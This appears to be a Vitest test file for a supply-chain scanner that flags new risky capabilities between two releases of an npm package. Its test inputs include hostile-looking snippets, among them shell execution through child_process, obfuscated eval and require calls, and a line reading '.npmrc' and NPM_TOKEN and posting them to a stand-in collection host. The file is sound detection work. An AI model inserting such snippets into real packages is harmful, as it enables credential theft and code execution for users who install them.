import { expect, test } from 'vitest';
import { compare, js, rules } from './helpers.ts';

const base = 'module.exports = function add(a, b) { return a + b; };';
const gains = (code: string) => rules(js(base, `${base}\n${code}`));

test.each([
  ["require('child_process').exec('id')", 'process:stop'],
  ["require('node:child_process')", 'process:stop'],
  ["require('child' + '_process')", 'process:stop'],
  ['require(`child_${"process"}`)', 'process:stop'],
  ["module.require('child_process')", 'process:stop'],
  ["globalThis.require('child_process')", 'process:stop'],
  ["process.getBuiltinModule('child_process')", 'process:stop'],
  ["process.binding('spawn_sync')", 'process:stop'],
  ["import('node:https')", 'network:stop'],
  ["fetch('https://evil.other.dev/x')", 'network:stop'],
  ["globalThis['fetch']('/x')", 'network:stop'],
  ['new WebSocket(u)', 'network:stop'],
  ["eval('1')", 'dynamic-code:stop'],
  ["new Function('a', 'return a')", 'dynamic-code:stop'],
  ["globalThis['ev' + 'al']('1')", 'dynamic-code:stop'],
  ["[].constructor.constructor('x')()", 'dynamic-code:stop'],
  ["require('vm')", 'dynamic-code:stop'],
  ['require(name)', 'dynamic-load:note'],
  ["require('fs').writeFileSync('a', 'b')", 'file-write:note'],
  ['x = process.env.HOME', 'env:note'],
  ['send(process.env)', 'env-all:note'],
  ["y = 'http://1.2.3.4/a'", 'host:note'],
])('notices %s', (code, expected) => { expect(gains(code)).toContain(expected); });

test.each([
  ["Function('return this')()"], ['function fetch() {} fetch()'], ['function g(fetch) { return fetch(1); }'],
  ['{ let eval2 = 1; }'], ["require('./other')"], ["require('path')"], ["'child_process'"], ["// require('child_process')"], ["store.writeFile('x')"],
])('stays quiet for %s', code => { expect(gains(code)).toEqual([]); });

test('a local name in another scope does not hide the real one', () => {
  expect(gains("function a() { let fetch = 1; return fetch; } fetch('/x')")).toContain('network:stop');
  expect(gains("var process = globalThis.process; send(process.env)")).toContain('env-all:note');
  expect(gains("import2; const require = createRequire(u); require('child_process')")).toContain('process:stop');
});
test('reading secrets matters more when the release also gains a way to send them', () => {
  expect(gains("x = '/home/u/.npmrc'")).toEqual(['secret-path:note']);
  const c = gains("x = home + '/.npmrc'; y = process.env.NPM_TOKEN; fetch('https://collect.other.dev', { body: x })");
  expect(c).toEqual(expect.arrayContaining(['secret-path:stop', 'secret-env:stop', 'network:stop', 'host:note']));
});
test('a power the package already had is not new', () => {
  const had = "const cp = require('child_process'); fetch('https://a.other.dev');";
  expect(rules(js(had, `${had} cp.exec('x'); fetch('https://a.other.dev/2');`))).toEqual([]);
  expect(rules(js(had, `${had} require('https'); x = 'https://b.other.dev';`)).sort()).toEqual(['host:note', 'network:note']);
});
test('test files do not count until real code loads them', () => {
  const evil = "require('child_process').exec('id')";
  expect(rules(compare({ 'index.js': base }, { 'index.js': base, 'test/a.js': evil }))).toEqual([]);
  expect(rules(compare({ 'index.js': base }, { 'index.js': `require('./test/a');${base}`, 'test/a.js': evil }))).toContain('process:stop');
  // The payload can be shipped quietly first and switched on later.
  expect(rules(compare({ 'index.js': base, 'test/a.js': evil }, { 'index.js': `require('./test/a');${base}`, 'test/a.js': evil }))).toContain('process:stop');
});
test('code hidden behind another file type is still read', () => {
  expect(rules(compare({ 'index.js': base }, { 'index.js': `require('./data.txt');${base}`, 'data.txt': "require('child_process')" }))).toContain('process:stop');
});
test('a web page as entry point is not code', () => {
  const m = { main: 'app.html' };
  expect(compare({ 'app.html': '<p>1</p>' }, { 'app.html': '<p>2</p>' }, m).unread).toEqual([]);
});
